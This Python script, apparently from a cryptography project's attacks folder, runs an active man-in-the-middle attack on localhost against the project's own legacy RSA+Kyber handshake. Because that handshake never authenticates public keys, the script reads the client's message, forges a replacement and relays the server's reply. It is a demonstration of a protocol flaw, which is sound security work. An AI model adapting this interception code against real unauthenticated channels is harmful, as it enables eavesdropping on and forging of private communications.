"""
Active man-in-the-middle against the ORIGINAL (v1, legacy/) protocol.

The v1 handshake never authenticates the RSA or Kyber public keys, so an in-path attacker can run
one handshake with the client and another with the server, reading and rewriting every message.

Usage (4 terminals, or see attacks/run_legacy_demo.sh):
  HPQ_PORT=65433 python legacy/server.py          # real server (moved to 65433)
  python attacks/mitm_legacy.py                   # attacker listens on 65432, forwards to 65433
  python legacy/client.py                         # unmodified client, talks to 65432
"""
import hashlib
import os
import socket
import struct
import sys

import oqs
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import padding as ap
from cryptography.hazmat.primitives.asymmetric import rsa
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

LISTEN = ("127.0.0.1", 65432)
UPSTREAM = ("127.0.0.1", int(os.environ.get("HPQ_UPSTREAM_PORT", 65433)))
KEM = "Kyber1024" if "Kyber1024" in oqs.get_enabled_kem_mechanisms() else oqs.get_enabled_kem_mechanisms()[0]
OAEP = ap.OAEP(mgf=ap.MGF1(algorithm=hashes.SHA256()), algorithm=hashes.SHA256(), label=None)


def send(s, b):
    s.sendall(struct.pack("!I", len(b)) + b)


def recv(s):
    def exact(n):
        d = b""
        while len(d) < n:
            c = s.recv(n - len(d))
            if not c:
                raise ConnectionError("closed")
            d += c
        return d

    return exact(struct.unpack("!I", exact(4))[0])


def main():
    m_priv = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    m_pem = m_priv.public_key().public_bytes(serialization.Encoding.PEM, serialization.PublicFormat.SubjectPublicKeyInfo)

    with socket.socket() as ls:
        ls.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        ls.bind(LISTEN)
        ls.listen(1)
        print(f"[mitm] listening on {LISTEN}, forwarding to {UPSTREAM}")
        victim, _ = ls.accept()

    with victim:
        # ---- act as the SERVER towards the victim client ----
        recv(victim)                       # client's RSA pub (ignored: we never need it)
        send(victim, m_pem)                # our RSA pub, accepted without any check
        with oqs.KeyEncapsulation(KEM) as kem_m:
            send(victim, kem_m.generate_keypair())   # our Kyber pub, accepted without any check
            aes_c = m_priv.decrypt(recv(victim), OAEP)
            ss_c = kem_m.decap_secret(recv(victim))
        key_c = hashlib.sha256(aes_c + ss_c).digest()
        nonce, ct, aad = recv(victim), recv(victim), recv(victim)
        plaintext = AESGCM(key_c).decrypt(nonce, ct, aad)
        print(f"[mitm] READ client message : {plaintext!r}")

        forged = plaintext.replace(b"love you", b"HACKED BY MITM:")
        print(f"[mitm] REWROTE it to       : {forged!r}")

        # ---- act as the CLIENT towards the real server ----
        with socket.create_connection(UPSTREAM) as up:
            send(up, m_pem)
            from cryptography.hazmat.primitives.serialization import load_pem_public_key
            srv_pub = load_pem_public_key(recv(up))
            srv_kyber_pk = recv(up)
            aes_u = os.urandom(32)
            send(up, srv_pub.encrypt(aes_u, OAEP))
            with oqs.KeyEncapsulation(KEM) as kem_u:
                ct_kem, ss_u = kem_u.encap_secret(srv_kyber_pk)
            send(up, ct_kem)
            key_u = hashlib.sha256(aes_u + ss_u).digest()
            n2 = os.urandom(12)
            send(up, n2); send(up, AESGCM(key_u).encrypt(n2, forged, aad)); send(up, aad)
            rn, rct, raad = recv(up), recv(up), recv(up)
            reply = AESGCM(key_u).decrypt(rn, rct, raad)
            print(f"[mitm] READ server reply   : {reply!r}")

        # ---- relay the reply back to the victim under the victim-side key ----
        n3 = os.urandom(12)
        send(victim, n3); send(victim, AESGCM(key_c).encrypt(n3, reply, aad)); send(victim, aad)
        print("[mitm] done. Neither side noticed anything.")


if __name__ == "__main__":
    sys.exit(main())
